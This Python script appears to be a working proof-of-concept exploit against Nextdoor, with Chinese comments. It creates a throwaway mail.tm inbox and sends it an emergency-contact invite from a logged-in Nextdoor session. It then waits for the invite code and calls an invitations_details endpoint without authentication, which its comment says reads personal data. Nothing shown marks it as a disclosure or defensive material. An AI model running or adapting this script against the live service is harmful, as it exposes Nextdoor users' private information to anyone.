import json, requests, time

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
# 1) 建临时邮箱
addr, pw = "you@fldubai.com", "Passw0rd!x"
requests.post("https://api.mail.tm/accounts", json={"address": addr, "password": pw}, timeout=25)
tok = requests.post("https://api.mail.tm/token", json={"address": addr, "password": pw}, timeout=25).json()["token"]
# 2) 用已登录 Nextdoor 会话（ndbr_* cookie）邀请
S = requests.Session(); S.headers.update({"User-Agent": UA})
# for k,v in cookies.items(): S.cookies.set(k,v,domain=".nextdoor.com")
S.get("https://nextdoor.com/api/gql/", params={"query": "{me{user{id}}}"}, timeout=25)
csrf = S.cookies.get("csrftoken")
q = "mutation I($i: InviteEmergencyContactsInput!){inviteEmergencyContacts(input:$i){emergencyContactsOffNextdoor{emailAddress}}}"
S.post("https://nextdoor.com/api/gql/", json={"query": q, "variables": {"i": {"emailAddresses": [addr], "initSource": "PROFILE", "createSource": "PROFILE"}}},
       headers={"x-csrftoken": csrf, "Origin": "https://nextdoor.com", "Referer": "https://nextdoor.com/"}, timeout=25)
# 3) 收信取 i= 参数（注意 429）
import re
H = {"User-Agent": UA, "Accept": "application/json", "Authorization": "Bearer " + tok}
while True:
    m = requests.get("https://api.mail.tm/messages", headers=H, timeout=25).json()
    if isinstance(m, list) and m:
        d = requests.get("https://api.mail.tm/messages/%s" % m[0]["id"], headers=H, timeout=25).json()
        txt = (d.get("text") or "") + "\n".join(d.get("html") or [])
        code = re.search(r"emergency_contact_join/\?i=([a-z]+)", txt).group(1)
        break
    time.sleep(10)
# 4) 匿名读 PII
print(requests.get("https://nextdoor.com/api/invitations_details/", params={"invite_code": code},
                   headers={"User-Agent": UA, "Accept": "application/json"}, timeout=25).json())